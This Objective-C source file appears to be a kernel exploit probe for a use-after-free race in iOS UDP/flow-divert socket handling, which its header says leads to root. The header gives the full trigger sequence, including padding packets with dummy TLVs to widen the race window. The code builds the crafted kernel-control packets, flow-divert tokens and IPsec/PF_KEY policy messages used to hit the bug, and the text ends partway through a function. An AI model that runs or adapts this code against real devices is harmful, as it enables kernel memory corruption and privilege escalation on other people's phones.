// ProbeSndUAF.m
//
// iOS 27.3 UDP/flow-divert "detach vs in-progress send" UAF probe.
// Candidate fix for CVE-2026-132409 (Kernel, use-after-free -> gain root privileges).
//
// 27.3 kernel (com.apple.kernel, iPhone15,2) adds a new 53-insn helper at
//   0xfffffff00a5c0934  (string "inp_sndinprog_cnt"):
//     if (inp->inp_sndinprog_cnt == 0) return;
//     socket_lock(so, 1);
//     inp->inp_sndingprog_waiters++;
//     while (inp->inp_sndinprog_cnt > 0)
//         msleep(&inp->inp_sndinprog_cnt, inpcb_mtx, PSOCK, "inp_sndinprog_cnt", NULL);
//     inp->inp_sndingprog_waiters--;
// and calls it immediately before in_pcbdetach() in:
//   udp_detach   (27.3 0xfffffff00a61dc7c, 41 insn; 27.0.1 0xfffffff00a5a2e44 / 27.2 0xfffffff00a5e9af8, 39 insn)
//   udp_abort    (27.3 0xfffffff00a61e4c8, 27 insn; 27.0.1 0xfffffff00a5a3688 / 27.2 0xfffffff00a5ea33c, 25 insn)
//   udp6_detach  (27.3 0xfffffff00a6c7830)
//   udp6_abort   (27.3 0xfffffff00a6c805c)
//   flow_divert_sofreelastref        (27.3 0xfffffff00a625034, inline flow_divert_disconnect_socket)
//   flow_divert_handle_connect_result(27.3 0xfffffff00a628e98, inline flow_divert_disconnect_socket)
//   flow_divert_disconnect_socket    (27.3 0xfffffff00a62e464)
//   flow_divert_close_all            (27.3 0xfffffff00a62ea28)
//   flow_divert close/detach path    (27.3 0xfffffff00a62f5d8)
// 26.7.4 does not have this change; 27.2 does not either -> 27-only fix.
//
// Trigger (inside app sandbox):
//   kctl socket connect(com.apple.flow-divert, 0x0FFFFFFF)  -> in-process group unit U
//   UDP socket + setsockopt(SOL_SOCKET, SO_FLOW_DIVERT_TOKEN) TLV CTL_UNIT = 0x0FFFFFFF
//   sendto() buffers a datagram in so_snd (flow-divert send_window is 0) and the kernel
//   enqueues a FLOW_DIVERT_PKT_CONNECT packet on our kctl socket.
//   We read CONNECT (conn_id) and send back FLOW_DIVERT_PKT_CONNECT_RESULT with
//   ERROR_CODE != 0. In the context of our send() on the kctl fd the kernel runs
//   flow_divert_handle_connect_result -> flow_divert_disable:
//     restores the UDP protosw, flushes the buffered datagram through pru_send =
//     udp_send -> udp_output (increments inp_sndinprog_cnt, drops the socket lock
//     around ip_output()).
//   A second thread calls close(udp_fd). The kctl writer holds no reference on the
//   UDP file, so close() does not wait for the in-flight udp_output: soclose ->
//   soclose_locked -> pru_detach = udp_detach -> in_pcbdetach while udp_output is
//   inside ip_output with the socket lock released.
//   On 27.0.1/27.2 udp_detach does not wait for inp_sndinprog_cnt; on 27.3 it drains.
//
// To make the overlap easy to hit, the CONNECT_RESULT packet carries hundreds of
// dummy TLVs (type 0xEE) in front of the real TLVs. handle_connect_result holds the
// socket mutex while it scans the packet for 7 TLV types (O(dummy_count) each),
// which keeps the socket lock held for hundreds of microseconds. The closer thread
// arrives while the kctl writer holds the socket mutex, blocks on the mutex, and is
// handed the lock exactly at udp_output's socket_unlock() before ip_output().
//
// Everything is best-effort and logged to probe.log; a panic is the interesting result.

#import <Foundation/Foundation.h>
#if __has_include(<pthread/qos.h>)
#include <pthread/qos.h>
#endif
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/socket.h>
#import <sys/ioctl.h>
#import <sys/time.h>
#import <netinet/in.h>
#import <arpa/inet.h>
#import <ifaddrs.h>
#import <net/if.h>
#import <poll.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef PF_SYSTEM
#define PF_SYSTEM 32
#endif
#ifndef AF_SYSTEM
#define AF_SYSTEM 32
#endif
#ifndef SYSPROTO_CONTROL
#define SYSPROTO_CONTROL 2
#endif
#ifndef AF_SYS_CONTROL
#define AF_SYS_CONTROL 2
#endif

#define SND_MAX_KCTL_NAME 96
#define SND_CTLIOCGINFO   0xC0644E03u
#define SND_FD_SENTINEL   0x0FFFFFFFu

#define SND_SO_FLOW_DIVERT_TOKEN 0x1106
#ifndef IP_BOUND_IF
#define IP_BOUND_IF 25
#endif
#define SND_TLV_CTL_UNIT         10
#define SND_TLV_ERROR_CODE       5
#define SND_TLV_SPACE_AVAILABLE  9
#define SND_PKT_CONNECT          1
#define SND_PKT_CONNECT_RESULT   2

/* IP_IPSEC_POLICY experiment (stage P / stage E).
 * 27.0.1 ip_output_list reaches ipsec4_getpolicybysock(so) after ip_insertoptions
 * when udp_output called ipsec_setsocket(m, so) (requires inp->inp_sp != NULL).
 * in_pcbdetach -> ipsec4_delete_pcbpolicy frees inp_sp/sp_in/sp_out and sets
 * inp_sp=NULL, so the same close-vs-udp_output race may produce a second UAF
 * (ipsec4_setspidx_inpcb bzero/writes spidx, ipsec4_getpolicybysock refcnt++).
 * Race socket must NOT set IP_OPTIONS here: opt==NULL avoids the known
 * ip_insertoptions bounds trap, so a timing miss stays harmless. */
#ifndef IP_IPSEC_POLICY
#define IP_IPSEC_POLICY 21
#endif
#define SND_SADB_X_EXT_POLICY       18
#define SND_IPSEC_POLICY_IPSEC      2
#define SND_IPSEC_POLICY_ENTRUST    3
#define SND_IPSEC_POLICY_BYPASS     4
#define SND_IPSEC_DIR_OUTBOUND      2
#define SND_IPSEC_MODE_TRANSPORT    1
#define SND_IPSEC_LEVEL_USE         1
#define SND_IPSEC_LEVEL_REQUIRE     2
#define SND_IPSEC_KIND_ENTRUST      0
#define SND_IPSEC_KIND_IPSEC        1
#define SND_IPSEC_KIND_BYPASS       2
#define SND_IPSEC_KIND_IPSEC_REQ    3
/* PF_KEY experiment: ip_output_list only calls ipsec4_getpolicybysock(so)
 * when ipsec_nonoffload_policy_count > 0 (27.0.1 0xa55eb20, counter
 * 0xfffffff00ad1c798, incremented in key_spdadd). Socket IP_IPSEC_POLICY alone
 * does not bump it. Test whether PF_KEY is reachable unprivileged and try to
 * add a harmless OUTBOUND NONE SPD policy for 203.0.113.1/32. */
#ifndef PF_KEY
#define PF_KEY 30
#endif
#ifndef PF_KEY_V2
#define PF_KEY_V2 2
#endif
#define SND_SADB_X_SPDADD        14
#define SND_SADB_EXT_ADDRESS_SRC 5
#define SND_SADB_EXT_ADDRESS_DST 6
#define SND_IPSEC_POLICY_NONE    1
struct snd_sadb_msg {
    uint8_t  sadb_msg_version;
    uint8_t  sadb_msg_type;
    uint8_t  sadb_msg_errno;
    uint8_t  sadb_msg_satype;
    uint16_t sadb_msg_len;
    uint16_t sadb_msg_reserved;
    uint32_t sadb_msg_seq;
    uint32_t sadb_msg_pid;
};
struct snd_sadb_address {
    uint16_t sadb_address_len;
    uint16_t sadb_address_exttype;
    uint8_t  sadb_address_proto;
    uint8_t  sadb_address_prefixlen;
    uint16_t sadb_address_reserved;
};
_Static_assert(sizeof(struct snd_sadb_msg) == 16, "sadb_msg size");
_Static_assert(sizeof(struct snd_sadb_address) == 8, "sadb_address size");
struct snd_sadb_x_policy {
    uint16_t sadb_x_policy_len;
    uint16_t sadb_x_policy_exttype;
    uint16_t sadb_x_policy_type;
    uint8_t  sadb_x_policy_dir;
    uint8_t  sadb_x_policy_reserved;
    uint32_t sadb_x_policy_id;
    uint32_t sadb_x_policy_reserved2;
};
struct snd_sadb_x_ipsecrequest {
    uint16_t sadb_x_ipsecrequest_len;
    uint16_t sadb_x_ipsecrequest_proto;
    uint8_t  sadb_x_ipsecrequest_mode;
    uint8_t  sadb_x_ipsecrequest_level;
    uint16_t sadb_x_ipsecrequest_reqid;
};
_Static_assert(sizeof(struct snd_sadb_x_policy) == 16, "sadb_x_policy size");
_Static_assert(sizeof(struct snd_sadb_x_ipsecrequest) == 8, "sadb_x_ipsecrequest size");

#define SND_PAD_TLVS    384          /* 384 * 9 = 3456 bytes of dummy TLVs */
#define SND_DEFAULT_PORT 9
#define SND_TEST_DEST   "203.0.113.1" /* TEST-NET-3 (no local-network prompt) */
#define SND_RESULT_PAD  "11"         /* pad TLVs for normal result; 00 = no pad */

#define SND_MAX_SECS    25.0

struct snd_sockaddr_ctl {
    uint8_t  sc_len;
    uint8_t  sc_family;
    uint16_t ss_sysaddr;
    uint32_t sc_id;
    uint32_t sc_unit;
    uint32_t sc_reserved[5];
};
_Static_assert(sizeof(struct snd_sockaddr_ctl) == 32, "sockaddr_ctl size");

struct snd_ctl_info {
    uint32_t ctl_id;
    char     ctl_name[SND_MAX_KCTL_NAME];
};
_Static_assert(sizeof(struct snd_ctl_info) == 100, "ctl_info size");

static double snd_now_s(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static inline uint64_t snd_now_ns(void) {
    return clock_gettime_nsec_np(CLOCK_UPTIME_RAW);
}

static inline void snd_pause(void) {
#if defined(__aarch64__)
    __asm__ volatile("yield" ::: "memory");
#else
    __asm__ volatile("" ::: "memory");
#endif
}

static void snd_write_last(NSString *s) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) return;
    NSString *p = [docs[0] stringByAppendingPathComponent:@"last_case.txt"];
    [s writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
}

static int snd_kctl_sock(void) {
    return socket(PF_SYSTEM, SOCK_DGRAM, SYSPROTO_CONTROL);
}

static uint32_t snd_resolve(const char *name, int *out_err) {
    int fd = snd_kctl_sock();
    if (fd < 0) {
        if (out_err) *out_err = errno;
        return 0;
    }
    struct snd_ctl_info ci;
    memset(&ci, 0, sizeof ci);
    strncpy(ci.ctl_name, name, SND_MAX_KCTL_NAME - 1);
    errno = 0;
    int r = ioctl(fd, SND_CTLIOCGINFO, &ci);
    int ee = errno;
    close(fd);
    if (out_err) *out_err = ee;
    return (r == 0) ? ci.ctl_id : 0;
}

// returns fd >= 0; *out_unit = assigned sc_unit (read via getpeername; kern_control
// has no getsockname).
static int snd_connect_unit(uint32_t cid, uint32_t unit_in, uint32_t *out_unit, int *out_err) {
    int fd = snd_kctl_sock();
    if (fd < 0) {
        if (out_err) *out_err = errno;
        return -1;
    }
    struct snd_sockaddr_ctl sc;
    memset(&sc, 0, sizeof sc);
    sc.sc_len = sizeof sc;
    sc.sc_family = AF_SYSTEM;
    sc.ss_sysaddr = AF_SYS_CONTROL;
    sc.sc_id = cid;
    sc.sc_unit = unit_in;
    errno = 0;
    int r = connect(fd, (struct sockaddr *)&sc, sizeof sc);
    int ee = errno;
    if (r != 0) {
        if (out_err) *out_err = ee;
        close(fd);
        return -1;
    }
    if (out_unit) {
        struct snd_sockaddr_ctl got;
        socklen_t gl = sizeof got;
        memset(&got, 0, sizeof got);
        if (getpeername(fd, (struct sockaddr *)&got, &gl) == 0 && gl >= 16) {
            *out_unit = got.sc_unit;
        } else {
            *out_unit = 0xFFFFFFFEu;
        }
    }
    if (out_err) *out_err = 0;
    return fd;
}

static size_t snd_put_tlv(uint8_t *p, uint8_t type, const void *val, uint32_t len) {
    uint32_t be = htonl(len);
    p[0] = type;
    memcpy(p + 1, &be, 4);
    if (len && val) memcpy(p + 5, val, len);
    return (size_t)5 + len;
}

// token for setsockopt(SO_FLOW_DIVERT_TOKEN): just a TLV list, no header.
static size_t snd_build_token(uint8_t *buf, uint32_t ctl_unit_host) {
    uint32_t cu = htonl(ctl_unit_host);
    return snd_put_tlv(buf, SND_TLV_CTL_UNIT, &cu, 4);
}

// Build FLOW_DIVERT_PKT_CONNECT_RESULT:
//   hdr { u8 packet_type = 2; u8 pad[3]; u32 conn_id (network order as received) }
//   [pad_count x dummy TLV type 0xEE len 4]
//   TLV ERROR_CODE (5) = 1
//   TLV SPACE_AVAILABLE (9) = 0
static size_t snd_build_result(uint8_t *buf, size_t cap, uint32_t conn_id_be,
                               int pad_count, uint32_t err_host) {
    if (cap < 64) return 0;
    memset(buf, 0, 8);
    buf[0] = SND_PKT_CONNECT_RESULT;
    memcpy(buf + 4, &conn_id_be, 4);
    size_t off = 8;
    uint32_t zero = 0;
    for (int i = 0; i < pad_count; i++) {
        if (off + 9 + 18 > cap) return 0;
        off += snd_put_tlv(buf + off, 0xEE, &zero, 4);
    }
    if (off + 18 > cap) return 0;
    uint32_t eb = htonl(err_host ? err_host : 1);
    uint32_t sb = htonl(0);
    off += snd_put_tlv(buf + off, SND_TLV_ERROR_CODE, &eb, 4);
    off += snd_put_tlv(buf + off, SND_TLV_SPACE_AVAILABLE, &sb, 4);
    return off;
}

// GROUP_INIT (packet type 6, conn_id 0):
//   TLV TOKEN_KEY (17) = 16 arbitrary bytes (required, size 1..1024)
//   TLV FLAGS (29)     = FLOW_DIVERT_GROUP_FLAG_NO_APP_MAP (1) in host byte order
//   (kernel handle_group_init stores the 4 flag bytes raw, no ntohl; on arm64 LE
//    the bytes must be 01 00 00 00, otherwise flow_divert_add_proc_info fails
//    the signing-id trie check with EPERM on the first sendto).
static size_t snd_build_group_init(uint8_t *buf, size_t cap) {
    if (cap < 64) return 0;
    memset(buf, 0, 8);
    buf[0] = 6; /* FLOW_DIVERT_PKT_GROUP_INIT; conn_id = 0 */
    size_t off = 8;
    uint8_t key[16];
    memset(key, 0x42, sizeof key);
    off += snd_put_tlv(buf + off, 17, key, sizeof key);
    uint32_t flags_le = 1; /* FLOW_DIVERT_GROUP_FLAG_NO_APP_MAP, host order */
    off += snd_put_tlv(buf + off, 29, &flags_le, sizeof flags_le);
    return off;
}

static int snd_send_group_init(int kfd, const char *tag) {
    uint8_t buf[128];
    size_t n = snd_build_group_init(buf, sizeof buf);
    errno = 0;
    ssize_t r = send(kfd, buf, n, 0);
    int e = errno;
    [[ProbeLog shared] log:@"snduaf: %s group_init len=%zu -> %zd errno=%d(%s)", tag, n, r, e, strerror(e)];
    return r == (ssize_t)n;
}

// Read packets from kctl fd until a CONNECT packet (type 1) is found.
// Returns: 1 = got CONNECT (*out_conn_be = conn_id network order), 0 = timeout/other.
static int snd_recv_connect(int kfd, uint32_t *out_conn_be, int timeout_ms,
                            uint8_t *first_bytes, int *out_len, int *out_type,
                            int *out_discarded, int *out_poll, int *out_recverr) {
    double t0 = snd_now_s();
    int discarded = 0;
    int last_poll = 0, last_rerr = 0;
    for (int tries = 0; tries < 8; tries++) {
        int remain = timeout_ms - (int)((snd_now_s() - t0) * 1000.0);
        if (remain < 0) remain = 0;
        struct pollfd pfd;
        pfd.fd = kfd;
        pfd.events = POLLIN;
        pfd.revents = 0;
        int pr = poll(&pfd, 1, remain);
        last_poll = (pr < 0) ? -errno : (pr == 0 ? 0 : (int)pfd.revents | 0x100);
        if (pr <= 0 || !(pfd.revents & POLLIN)) break;
        uint8_t buf[4096];
        errno = 0;
        ssize_t n = recv(kfd, buf, sizeof buf, 0);
        last_rerr = (n < 0) ? errno : 0;
        if (n < 0) break;
        if (out_type) *out_type = (n > 0) ? buf[0] : -1;
        if (out_len) *out_len = (int)n;
        if (first_bytes) {
            int c = (int)n < 16 ? (int)n : 16;
            memcpy(first_bytes, buf, c);
        }
        if (n >= 8 && buf[0] == SND_PKT_CONNECT) {
            memcpy(out_conn_be, buf + 4, 4);
            if (out_discarded) *out_discarded = discarded;
            if (out_poll) *out_poll = last_poll;
            if (out_recverr) *out_recverr = last_rerr;
            return 1;
        }
        discarded++;
    }
    if (out_discarded) *out_discarded = discarded;
    if (out_poll) *out_poll = last_poll;
    if (out_recverr) *out_recverr = last_rerr;
    return 0;
}

// Non-blocking drain of any extra kernel->provider packets (CLOSE/DATA/...).
static int snd_drain_kfd(int kfd) {
    int n = 0;
    uint8_t buf[4096];
    for (int i = 0; i < 32; i++) {
        ssize_t r = recv(kfd, buf, sizeof buf, MSG_DONTWAIT);
        if (r < 0) break;
        n++;
    }
    return n;
}

static int g_snd_ifindex = 0;
static char g_snd_ifname[IFNAMSIZ + 1] = "";
static int g_snd_boundif_logged = 0;

// Find the interface index the kernel would use to reach dst: connect() a UDP
// socket to dst (no packets), getsockname() -> local IPv4 -> getifaddrs match.
static int snd_find_ifindex(struct sockaddr_in *dst, char *name_out, size_t name_cap) {
    int ifindex = 0;
    name_out[0] = 0;
    int tf = socket(AF_INET, SOCK_DGRAM, 0);
    if (tf >= 0) {
        if (connect(tf, (struct sockaddr *)dst, sizeof *dst) == 0) {
            struct sockaddr_in local;
            socklen_t ll = sizeof local;
            memset(&local, 0, sizeof local);
            if (getsockname(tf, (struct sockaddr *)&local, &ll) == 0 && local.sin_addr.s_addr != 0) {
                struct ifaddrs *ifa = NULL;
                if (getifaddrs(&ifa) == 0) {
                    for (struct ifaddrs *p = ifa; p; p = p->ifa_next) {
                        if (!p->ifa_addr || p->ifa_addr->sa_family != AF_INET) continue;
                        struct sockaddr_in *sin = (struct sockaddr_in *)(void *)p->ifa_addr;
                        if (sin->sin_addr.s_addr == local.sin_addr.s_addr) {
                            unsigned idx = if_nametoindex(p->ifa_name);
                            if (idx) {
                                ifindex = (int)idx;
                                strncpy(name_out, p->ifa_name, name_cap - 1);
                                name_out[name_cap - 1] = 0;
                                break;
                            }
                        }
                    }
                    freeifaddrs(ifa);
                }
            }
        }
        close(tf);
    }
    if (!ifindex) {
        struct ifaddrs *ifa = NULL;
        if (getifaddrs(&ifa) == 0) {
            const char *pref[3] = { "en0", "pdp_ip0", "lo0" };
            for (int k = 0; k < 3 && !ifindex; k++) {
                for (struct ifaddrs *p = ifa; p; p = p->ifa_next) {
                    if ((p->ifa_flags & IFF_UP) == 0) continue;
                    if (p->ifa_addr && p->ifa_addr->sa_family != AF_INET) continue;
                    if (strcmp(p->ifa_name, pref[k]) == 0) {
                        unsigned idx = if_nametoindex(p->ifa_name);
                        if (idx) {
                            ifindex = (int)idx;
                            strncpy(name_out, p->ifa_name, name_cap - 1);
                            name_out[name_cap - 1] = 0;
                            break;
                        }
                    }
                }
            }
            freeifaddrs(ifa);
        }
    }
    return ifindex;
}

static int snd_make_udp(struct sockaddr_in *dst, int use_options, int use_boundif,
                        int *out_opt_err, int *out_sndbuf_err) {
    int u = socket(AF_INET, SOCK_DGRAM, 0);
    if (u < 0) return -1;
    if (out_opt_err) *out_opt_err = 0;
    if (out_sndbuf_err) *out_sndbuf_err = 0;
    int sndbuf = 32768;
    if (setsockopt(u, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof sndbuf) != 0) {
        if (out_sndbuf_err) *out_sndbuf_err = errno;
    }
    if (use_options) {
        uint8_t opts[4] = { 1, 1, 1, 0 }; /* NOP,NOP,NOP,EOL */
        if (setsockopt(u, IPPROTO_IP, IP_OPTIONS, opts, sizeof opts) != 0) {
            if (out_opt_err) *out_opt_err = errno;
        }
    }
    if (use_boundif && g_snd_ifindex > 0) {
        int idx = g_snd_ifindex;
        if (setsockopt(u, IPPROTO_IP, IP_BOUND_IF, &idx, sizeof idx) != 0) {
            if (out_sndbuf_err && *out_sndbuf_err == 0) *out_sndbuf_err = errno;
        }
    }
    struct sockaddr_in any;
    memset(&any, 0, sizeof any);
    any.sin_len = sizeof any;
    any.sin_family = AF_INET;
    any.sin_port = 0;
    any.sin_addr.s_addr = htonl(INADDR_ANY);
    (void)bind(u, (struct sockaddr *)&any, sizeof any);
    (void)dst;
    return u;
}

// ---------------------------------------------------------------------------
// IP_IPSEC_POLICY helpers (stage P / stage P2 / stage E)
// ---------------------------------------------------------------------------
static const char *snd_ipsec_kind_name(int kind) {
    switch (kind) {
        case SND_IPSEC_KIND_ENTRUST: return "entrust";
        case SND_IPSEC_KIND_IPSEC:   return "ipsec-esp-use";
        case SND_IPSEC_KIND_BYPASS:  return "bypass";
        case SND_IPSEC_KIND_IPSEC_REQ: return "ipsec-esp-require";
        default: return "?";
    }
}

// Build a sadb_x_policy (host byte order, matches in-kernel struct layout):
//   ENTRUST/BYPASS : 16 bytes, policy_len=2 (units of 8 bytes)
//   IPSEC          : 16 + 8 bytes ipsecrequest (ESP, transport, level USE),
//                    policy_len=3; req.len is true byte length (8).
static size_t snd_build_secpolicy(uint8_t *buf, size_t cap, int kind) {
    if (cap < 24) return 0;
    memset(buf, 0, cap);
    struct snd_sadb_x_policy *p = (struct snd_sadb_x_policy *)(void *)buf;
    p->sadb_x_policy_exttype = SND_SADB_X_EXT_POLICY;
    p->sadb_x_policy_dir = SND_IPSEC_DIR_OUTBOUND;
    if (kind == SND_IPSEC_KIND_IPSEC || kind == SND_IPSEC_KIND_IPSEC_REQ) {
        p->sadb_x_policy_len = 3;
        p->sadb_x_policy_type = SND_IPSEC_POLICY_IPSEC;
        struct snd_sadb_x_ipsecrequest *r =
            (struct snd_sadb_x_ipsecrequest *)(void *)(buf + sizeof(*p));
        r->sadb_x_ipsecrequest_len = (uint16_t)sizeof(*r);
        r->sadb_x_ipsecrequest_proto = IPPROTO_ESP;
        r->sadb_x_ipsecrequest_mode = SND_IPSEC_MODE_TRANSPORT;
        r->sadb_x_ipsecrequest_level = (kind == SND_IPSEC_KIND_IPSEC_REQ)
                                       ? SND_IPSEC_LEVEL_REQUIRE : SND_IPSEC_LEVEL_USE;
        r->sadb_x_ipsecrequest_reqid = 0;
        return 24;
    }
    p->sadb_x_policy_len = 2;
    p->sadb_x_policy_type = (kind == SND_IPSEC_KIND_BYPASS)
                            ? SND_IPSEC_POLICY_BYPASS : SND_IPSEC_POLICY_ENTRUST;
    return 16;
}

static int snd_set_ipsec_policy(int u, int kind, int *out_err) {
    uint8_t buf[32];
    size_t n = snd_build_secpolicy(buf, sizeof buf, kind);
    errno = 0;
    int r = setsockopt(u, IPPROTO_IP, IP_IPSEC_POLICY, buf, (socklen_t)n);
    int e = (r == 0) ? 0 : errno;
    if (out_err) *out_err = e;
    return r;
}

// Stage P3: IP_IPSEC_POLICY type IPSEC + level REQUIRE with no SA. If
// ip_output_list actually consults the socket policy (ipsec_nonoffload_policy_count
// > 0), the packet is dropped and sendto() fails; if the lookup is skipped the
// sendto returns 8. Returns sendto() result (8 = policy path inactive, <0 = active).
static int snd_ipsec_require_test(struct sockaddr_in *dst, const char *tag) {
    int u = socket(AF_INET, SOCK_DGRAM, 0);
    if (u < 0) {
        [[ProbeLog shared] log:@"snduaf: %s socket fail errno=%d", tag, errno];
        return 0;
    }
    int pe = 0;
    int pr = snd_set_ipsec_policy(u, SND_IPSEC_KIND_IPSEC_REQ, &pe);
    [[ProbeLog shared] log:@"snduaf: %s setsockopt(IP_IPSEC_POLICY ipsec-esp-require) ret=%d errno=%d(%s)",
        tag, pr, pe, strerror(pe)];
    int sret = 0;
    if (pr == 0) {
        uint8_t b[8];
        memset(b, 0x51, sizeof b);
        errno = 0;
        ssize_t sr = sendto(u, b, sizeof b, 0, (struct sockaddr *)dst, sizeof *dst);
        int se = errno;
        sret = (int)sr;
        int soerr = -1;
        socklen_t sl = sizeof soerr;
        (void)getsockopt(u, SOL_SOCKET, SO_ERROR, &soerr, &sl);
        [[ProbeLog shared] log:@"snduaf: %s sendto(8) -> %zd errno=%d(%s) soerr=%d",
            tag, sr, se, strerror(se), soerr];
    }
    close(u);
    return sret;
}

// Stage K: is PF_KEY reachable and can we add a harmless OUTBOUND SPD policy
// (IPSEC_POLICY_NONE, dst 203.0.113.1/32) via SADB_X_SPDADD?
// Returns 1 if the kernel replied with errno == 0.
static int snd_pfkey_spdadd_test(struct sockaddr_in *dst) {
    (void)dst;
    uint8_t buf[96];
    memset(buf, 0, sizeof buf);
    struct snd_sadb_msg *msg = (struct snd_sadb_msg *)(void *)buf;
    msg->sadb_msg_version = PF_KEY_V2;
    msg->sadb_msg_type = SND_SADB_X_SPDADD;
    msg->sadb_msg_satype = 0;
    msg->sadb_msg_len = 10; /* 80 bytes / 8 */
    msg->sadb_msg_seq = 1;
    msg->sadb_msg_pid = 0;

    struct snd_sadb_address *sa = (struct snd_sadb_address *)(void *)(buf + 16);
    sa->sadb_address_len = 3; /* 24 bytes / 8 */
    sa->sadb_address_exttype = SND_SADB_EXT_ADDRESS_SRC;
    sa->sadb_address_proto = 0;
    sa->sadb_address_prefixlen = 0;
    struct sockaddr_in *sin = (struct sockaddr_in *)(void *)(buf + 24);
    sin->sin_len = sizeof *sin;
    sin->sin_family = AF_INET;
    sin->sin_port = 0;
    sin->sin_addr.s_addr = htonl(INADDR_ANY);

    struct snd_sadb_address *da = (struct snd_sadb_address *)(void *)(buf + 40);
    da->sadb_address_len = 3;
    da->sadb_address_exttype = SND_SADB_EXT_ADDRESS_DST;
    da->sadb_address_proto = 0;
    da->sadb_address_prefixlen = 32;
    struct sockaddr_in *din = (struct sockaddr_in *)(void *)(buf + 48);
    din->sin_len = sizeof *din;
    din->sin_family = AF_INET;
    din->sin_port = 0;
    din->sin_addr.s_addr = inet_addr(SND_TEST_DEST);

    struct snd_sadb_x_policy *pol = (struct snd_sadb_x_policy *)(void *)(buf + 64);
    pol->sadb_x_policy_len = 2; /* 16 bytes / 8 */
    pol->sadb_x_policy_exttype = SND_SADB_X_EXT_POLICY;
    pol->sadb_x_policy_type = SND_IPSEC_POLICY_NONE;
    pol->sadb_x_policy_dir = SND_IPSEC_DIR_OUTBOUND;

    errno = 0;
    int fd = socket(PF_KEY, SOCK_RAW, PF_KEY_V2);
    int fe = errno;
    [[ProbeLog shared] log:@"snduaf: K socket(PF_KEY, SOCK_RAW, PF_KEY_V2) -> fd=%d errno=%d(%s)",
        fd, fe, strerror(fe)];
    if (fd < 0) return 0;

    errno = 0;
    ssize_t sr = send(fd, buf, 80, 0);
    int se = errno;
    if (sr < 0) {
        struct sockaddr ks;
        memset(&ks, 0, sizeof ks);
        ks.sa_len = sizeof ks;
        ks.sa_family = PF_KEY;
        errno = 0;
        sr = sendto(fd, buf, 80, 0, &ks, sizeof ks);
        se = errno;
        [[ProbeLog shared] log:@"snduaf: K sendto(PF_KEY SPDADD NONE 80) -> %zd errno=%d(%s)", sr, se, strerror(se)];
    } else {
        [[ProbeLog shared] log:@"snduaf: K send(PF_KEY SPDADD NONE 80) -> %zd errno=%d(%s)", sr, se, strerror(se)];
    }

    int ok = 0;
    if (sr >= 0) {
        struct pollfd pfd;
        pfd.fd = fd;
        pfd.events = POLLIN;
        pfd.revents = 0;
        int pr = poll(&pfd, 1, 200);
        if (pr > 0 && (pfd.revents & POLLIN)) {
            uint8_t rbuf[512];
            errno = 0;
            ssize_t rr = recv(fd, rbuf, sizeof rbuf, 0);
            int re = errno;
            unsigned rtype = 0, rerr = 0, rlen = 0, rver = 0;
            if (rr >= 16) {
                struct snd_sadb_msg *rm = (struct snd_sadb_msg *)(void *)rbuf;
                rver = rm->sadb_msg_version;
                rtype = rm->sadb_msg_type;
                rerr = rm->sadb_msg_errno;
                rlen = rm->sadb_msg_len;
            }
            [[ProbeLog shared] log:@"snduaf: K PF_KEY reply n=%zd errno=%d(%s) version=%u type=%u errno_field=%u len=%u",
                rr, re, strerror(re), rver, rtype, rerr, rlen];
            if (rr >= 16 && rtype == SND_SADB_X_SPDADD && rerr == 0) ok = 1;
        } else {
            [[ProbeLog shared] log:@"snduaf: K PF_KEY no reply within 200ms poll=%d revents=%#x", pr, pfd.revents];
        }
    }
    close(fd);
    return ok;
}

// Stage P: can an unprivileged app install IP_IPSEC_POLICY (so inp_sp != NULL)?
// Returns a bitmask of kinds that setsockopt accepted. Also sends 8 bytes on a
// successful policy to see whether the normal (non-flow-divert) send path works.
static int snd_ipsec_policy_probe(struct sockaddr_in *dst) {
    const int kinds[3] = { SND_IPSEC_KIND_ENTRUST, SND_IPSEC_KIND_IPSEC, SND_IPSEC_KIND_BYPASS };
    int mask = 0;
    for (int i = 0; i < 3; i++) {
        int kind = kinds[i];
        int u = socket(AF_INET, SOCK_DGRAM, 0);
        if (u < 0) {
            [[ProbeLog shared] log:@"snduaf: P ipsec_policy kind=%s socket fail errno=%d", snd_ipsec_kind_name(kind), errno];
            continue;
        }
        int pe = 0;
        int r = snd_set_ipsec_policy(u, kind, &pe);
        [[ProbeLog shared] log:@"snduaf: P ipsec_policy kind=%s setsockopt(IP_IPSEC_POLICY) -> ret=%d errno=%d(%s)",
            snd_ipsec_kind_name(kind), r, pe, strerror(pe)];
        if (r == 0) {
            mask |= (1 << kind);
            uint8_t b[8];
            memset(b, 0x50, sizeof b);
            errno = 0;
            ssize_t sr = sendto(u, b, sizeof b, 0, (struct sockaddr *)dst, sizeof *dst);
            int se = errno;
            int soerr = -1;
            socklen_t sl = sizeof soerr;
            (void)getsockopt(u, SOL_SOCKET, SO_ERROR, &soerr, &sl);
            [[ProbeLog shared] log:@"snduaf: P ipsec_policy kind=%s sendto(8) -> %zd errno=%d(%s) soerr=%d",
                snd_ipsec_kind_name(kind), sr, se, strerror(se), soerr];
        }
        close(u);
    }
    snd_write_last([NSString stringWithFormat:@"snduaf: P ipsec_mask=%d", mask]);
    return mask;
}

// Stage P2: one complete (no race) flow-divert disable with an IPsec policy on
// the UDP socket (no IP_OPTIONS). Validates that policy + unit token coexist and
// that flow_divert_disable -> udp_output -> ip_output_list -> ipsec4_getpolicybysock
// does not panic on the normal path.
static int snd_group_single_shot(struct sockaddr_in *dst, uint32_t group, int ipsec_kind, const char *tag) {
    int u = snd_make_udp(dst, 0, 1, NULL, NULL);
    if (u < 0) {
        [[ProbeLog shared] log:@"snduaf: %s socket fail errno=%d", tag, errno];
        return 0;
    }
    if (ipsec_kind >= 0) {
        int pe = 0;
        int r = snd_set_ipsec_policy(u, ipsec_kind, &pe);
        [[ProbeLog shared] log:@"snduaf: %s policy=%s ret=%d errno=%d(%s)",
            tag, snd_ipsec_kind_name(ipsec_kind), r, pe, strerror(pe)];
        if (r != 0) { close(u); return 0; }
    }
    uint8_t tok[64];
    size_t tl = 0;
    uint32_t zero = 0;
    tl += snd_put_tlv(tok + tl, SND_TLV_CTL_UNIT, &zero, 4);
